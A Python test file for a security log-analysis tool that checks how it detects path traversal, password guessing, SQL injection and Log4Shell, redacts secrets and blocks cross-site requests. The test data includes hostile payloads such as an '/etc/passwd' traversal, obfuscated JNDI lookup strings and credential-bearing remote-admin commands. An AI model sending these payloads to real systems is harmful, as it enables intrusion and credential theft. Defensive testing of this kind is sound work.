"""One test for each fault that an outside review of the code found."""

import gzip
import time
from datetime import UTC, datetime, timedelta

import httpx
import pytest
from fastapi.testclient import TestClient
from neo4j.exceptions import AuthError
from pydantic import BaseModel, SecretStr

from cyberinv.config import get_settings
from cyberinv.desk import Desk
from cyberinv.detect.signin import SigninDetector
from cyberinv.detect.web import detect_web
from cyberinv.intake import files
from cyberinv.intake.events import Event, parse_line, read_events
from cyberinv.intake.files import BadLog, LogFile, open_logs
from cyberinv.intake.merge import Origins, read_logs
from cyberinv.intake.redact import Redactor
from cyberinv.investigate.case import CaseBuilder
from cyberinv.investigate.models import Models, ModelsUnavailable, Provider
from cyberinv.main import app

START = datetime(2026, 12, 27, 9, tzinfo=UTC)
KEY = SecretStr("k")


def hit(target, status=200, method="GET", ip="203.0.113.9", second=0, user="-", agent="x"):
    stamp = (START + timedelta(seconds=second)).strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - {user} [{stamp}] "{method} {target} HTTP/1.1" {status} 10 "-" "{agent}"'


def rules(lines):
    return {(f.rule, f.outcome) for f in detect_web(read_events(lines))}


def ssh(message, second=0, host="srv"):
    return f"{(START + timedelta(seconds=second)).isoformat()} {host} useradd[1]: {message}"


class Say(BaseModel):
    text: str


def models(handler, chain=("gemini",), **more):
    client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    return Models([Provider(kind, f"{kind}-1", KEY) for kind in chain], client, **more)


def gemini(_):
    part = {"content": {"parts": [{"text": '{"text":"hi"}'}]}}
    return httpx.Response(200, json={"candidates": [part]})


# Cases that failed


async def test_a_folder_that_cannot_be_written_never_stops_a_case(tmp_path):
    blocked = tmp_path / "file"
    blocked.write_text("not a folder")
    assert (await models(gemini, cache=blocked / "cache").ask(Say, "s", "q")).text == "hi"


async def test_a_damaged_kept_answer_is_asked_again(tmp_path):
    asked = models(gemini, cache=tmp_path)
    await asked.ask(Say, "s", "q")
    for kept in tmp_path.iterdir():
        kept.write_text('{"model": "m", "answer": {"other": 1}}')
    assert (await asked.ask(Say, "s", "q")).text == "hi"


async def test_a_refused_key_is_not_tried_again_for_every_question():
    seen = []

    def handler(request):
        seen.append(request.url.host)
        if "google" in request.url.host:
            return httpx.Response(403)
        return httpx.Response(200, json={"choices": [{"message": {"content": '{"text":"hi"}'}}]})

    both = models(handler, ("gemini", "groq"))
    for n in range(4):
        await both.ask(Say, "s", f"q{n}")
    assert len([host for host in seen if "google" in host]) == 1
    with pytest.raises(ModelsUnavailable):
        await models(lambda _: httpx.Response(401)).ask(Say, "s", "q")


async def test_a_short_rest_is_waited_for_but_a_long_one_is_not():
    waits = iter(["0.3"])

    def handler(_):
        wait = next(waits, None)
        return httpx.Response(429, headers={"retry-after": wait}) if wait else gemini(_)

    hurried = models(handler, patience=0.1)
    assert (await hurried.ask_patiently(Say, "s", "q")).text == "hi"
    gone = models(lambda _: httpx.Response(429, headers={"retry-after": "9000"}))
    with pytest.raises(ModelsUnavailable):
        await gone.ask_patiently(Say, "s", "q")
    assert gone.calls == 1


def test_huge_numbers_do_not_stop_the_reader():
    assert not rules([hit("/?id=" + "1" * 5000)])
    event = parse_line('{"a": ' + "1" * 5000 + "}", 1)
    assert event is not None and event.kind == "text"
    assert parse_line('{"path": "/a", "status": "²"}', 1).fields["status"] == 0


def test_a_wrong_database_password_is_an_error_and_not_a_wait(monkeypatch):
    def refuse(*_):
        raise AuthError("no")

    monkeypatch.setattr("cyberinv.desk.loaded_version", refuse)
    get_settings.cache_clear()
    with TestClient(app, base_url="http://localhost") as client:
        for _ in range(100):
            if app.state.desk.broken:
                break
            time.sleep(0.1)
        assert app.state.desk.broken
        assert client.get("/api/health").json()["status"] == "degraded"
    get_settings.cache_clear()


def test_a_damaged_gzip_is_refused_and_deleted(monkeypatch):
    async def ready(self):
        self.ready = True

    monkeypatch.setattr(Desk, "_prepare", ready)
    get_settings.cache_clear()
    whole = bytearray(gzip.compress(b"a line of a log\n" * 5000))
    whole[12:40] = b"\xff" * 28
    with TestClient(app, base_url="http://localhost") as client:
        reply = client.post("/api/cases", files={"file": ("a.gz", bytes(whole))})
        assert reply.status_code == 422 and "damaged" in reply.json()["detail"]
        assert not list(app.state.desk.inbox.iterdir())
    get_settings.cache_clear()


# Attacks that were missed


@pytest.mark.parametrize("user", ["a b", 'a b" x', "a [b] c"])
def test_a_strange_user_name_does_not_hide_the_request(user):
    line = hit("/../../../../etc/passwd", user=user.replace('"', r"\x22"))
    assert ("path-traversal", "possible") in rules([line])


def test_wordpress_password_guessing():
    wrong = [hit("/wp-login.php", 200, "POST", second=n) for n in range(50)]
    assert rules(wrong) == {("password-guessing", "attempt")}
    right = hit("/wp-login.php", 302, "POST", second=55)
    assert ("password-guessed", "possible") in rules([*wrong, right])
    assert not rules([right])


def test_windows_sign_ins_are_counted_for_the_account_that_signs_in():
    record = '{{"EventID": "4625", "Channel": "Security", "SubjectUserName": "-", '
    record += '"TargetUserName": "user{0}", "IpAddress": "203.0.113.5", '
    record += '"@timestamp": "2026-12-27T09:00:0{0}Z"}}'
    detector = SigninDetector()
    for event in read_events(record.format(n) for n in range(8)):
        detector.add(event)
    [found] = detector.findings()
    assert found.techniques == ("T1110.003",)


def test_log4shell_in_a_header():
    for text in ("${jndi:ldap://x/a}", "${${lower:j}ndi:ldap://x/a}"):
        assert rules([hit("/", agent=text)]) == {("header-injection", "attempt")}
    assert not rules([hit("/", agent="Mozilla/5.0 (X11; Linux) $5 {a}")])


def service(name, line):
    return f"{name}  | {line}"


def inside(target, status, second, ip="172.18.0.66", name="api-1"):
    return service(name, hit(target, status, "POST", ip, second))


def test_an_attacker_inside_the_network_is_not_taken_for_a_proxy():
    lines = [service("web-1", hit("/", ip=f"203.0.113.{n}")) for n in range(1, 5)]
    lines += [inside("/login", 401, n) for n in range(12)]
    assert ("password-guessing", "attempt") in rules(lines)


def test_two_attacked_computers_are_both_named():
    attack = hit("/i?id=1%20UNION%20SELECT%201")
    case = CaseBuilder().build(read_events([service("a-1", attack), service("b-1", attack)]))
    assert {c.host for c in case.clues} == {"HOST-1", "HOST-2"}


# Clean logs that were accused


def test_a_new_account_alone_is_not_a_break_in():
    lines = [ssh("new user: name=postgres, UID=113"), ssh("new user: name=backdoor", 60, "store2")]
    case = CaseBuilder().build(read_events(lines))
    assert not case.supported
    assert len(case.clues) == 2 and {c.host for c in case.clues} == {"HOST-1", "HOST-2"}


def test_a_sign_in_long_after_the_guessing_is_somebody_else():
    wrong = [hit("/login", 401, "POST", second=n) for n in range(12)]
    late = hit("/login", 200, "POST", second=60 * 24 * 3600)
    assert rules([*wrong, late]) == {("password-guessing", "attempt")}


def untimed(status, ip="203.0.113.9"):
    return f'INFO:     {ip}:4000 - "POST /login HTTP/1.1" {status}'


def test_without_times_only_failures_in_a_row_count():
    office = [untimed(401), untimed(200)] * 30
    assert not rules(office)
    found = list(detect_web(read_events([untimed(401)] * 12 + [untimed(200)])))
    assert [f.rule for f in found] == ["password-guessing", "password-guessed"]
    assert "minutes" not in found[0].reason


def test_all_visitors_behind_one_proxy_are_not_one_guesser():
    lines = [*[untimed(401, "172.18.0.3")] * 12, untimed(200, "172.18.0.3")]
    assert ("password-guessed", "attempt") in rules(lines)


def test_a_proxy_is_recognised_between_two_files_without_names():
    seen = [("/", 200), *[("/login", 401)] * 12, ("/login", 200)]
    outer = [hit(t, s, "POST", f"203.0.113.{n}", n) for n, (t, s) in enumerate(seen, start=1)]
    inner = [hit(t, s, "POST", "172.18.0.3", n) for n, (t, s) in enumerate(seen, start=1)]
    logs = [LogFile("access.log", iter(outer)), LogFile("app.log", iter(inner))]
    assert not list(detect_web(read_logs(logs, Origins())))


# Private text


@pytest.mark.parametrize(
    "text",
    [
        "tool --password hunter2", "xfreerdp /u:joe /p:hunter2", "wmic /password:hunter2 os",
        "schtasks /create /tn x /ru joe /rp hunter2", "/login?user=a&pass=hunter2",
        r"net use \\srv\c$ hunter2 /user:joe", r"net use Z: \\srv\c$ hunter2",
        "mail hunter2%40corp.example", "mail hunter2%2540corp.example", "?q=%2010.77.1.3",
        "The address is 10.77.1.3.",
    ],
)  # fmt: skip
def test_nothing_private_passes(text):
    out = Redactor().text(text)
    assert "hunter2" not in out and "10.77" not in out, out


def test_ordinary_percent_signs_stay():
    text = r"%ADMIN% %APPDATA%\x 100% /passwd HTTP"
    assert Redactor().text(text) == text


@pytest.mark.parametrize(
    "message",
    [
        "add 'marlene' to group 'sudo'", "session opened for user marlene(uid=1000)",
        "password changed for marlene", "marlene : TTY=pts/0 ; PWD=/ ; USER=root",
    ],
)  # fmt: skip
def test_names_in_linux_messages_are_learned(message):
    r = Redactor()
    r.learn(Event(1, "auth", fields={"message": message}))
    assert "marlene" not in r.text(f"{message} /srv/marlene")


# Slow or hungry input


def test_a_file_without_line_breaks_is_read_in_pieces(tmp_path, monkeypatch):
    monkeypatch.setattr(files, "MAX_UNPACKED", 5_000_000)
    path = tmp_path / "one-line"
    path.write_bytes(b"\xff\xfe" + "a".encode("utf-16-le") * 8_000_000)
    with pytest.raises(BadLog, match="larger"), open_logs(path) as [log]:
        assert all(len(line) <= files.MAX_LINE for line in log.lines)


def test_hostile_lines_are_read_quickly():
    start = time.monotonic()
    detector = SigninDetector()
    for n in range(20_000):
        moment = START + timedelta(seconds=n / 100)
        message = {"message": f"Failed password for u{n}"}
        detector.add(Event(n, "auth", moment, "srv", f"u{n}", "203.0.113.5", message))
    Redactor().short("ab" * 32_000 + "@", 300)
    Redactor().text("ab" * 32_000 + "@")
    for text in ("sleep" + " " * 16_000, "/*" * 100_000, "sleep " * 20_000):
        list(detect_web([parse_line(hit("/?q=" + text), 1)]))
    assert time.monotonic() - start < 4


# Other websites


@pytest.mark.parametrize(
    ("headers", "allowed"),
    [
        ({}, True),
        ({"sec-fetch-site": "same-origin"}, True),
        ({"origin": "http://localhost"}, True),
        ({"sec-fetch-site": "same-site"}, False),
        ({"sec-fetch-site": "cross-site"}, False),
        ({"origin": "http://evil.test"}, False),
        ({"origin": "http://localhost:3999"}, False),
        ({"host": "evil.test"}, False),
        ({"host": "localhost.evil.test"}, False),
    ],
)
def test_only_the_own_page_may_open_a_case(headers, allowed):
    get_settings.cache_clear()
    with TestClient(app, base_url="http://localhost") as client:
        reply = client.post("/api/cases", files={"file": ("a", b"")}, headers=headers)
        assert (reply.status_code != 403) is allowed
        if "host" in headers:
            assert client.get("/api/health", headers=headers).status_code == 403
    get_settings.cache_clear()


# Faults that only real public logs showed


def test_old_linux_systems_write_failed_sign_ins_differently():
    line = (
        "Jun 15 02:04:{:02} combo sshd(pam_unix)[2]: authentication failure; logname= uid=0 "
        "euid=0 tty=NODEVssh ruser= rhost=203.0.113.5  user=root"
    )
    detector = SigninDetector()
    for event in read_events(line.format(n) for n in range(12)):
        detector.add(event)
    [found] = detector.findings()
    assert (found.rule, found.ip, found.count) == ("signin-guessing", "203.0.113.5", 12)


def test_asking_again_for_one_missing_page_is_not_a_search():
    assert not rules([hit("/downloads/product_1", 404, second=n) for n in range(200)])
    many = [hit(f"/page{n}", 404, second=n) for n in range(40)]
    assert rules(many) == {("path-guessing", "attempt")}
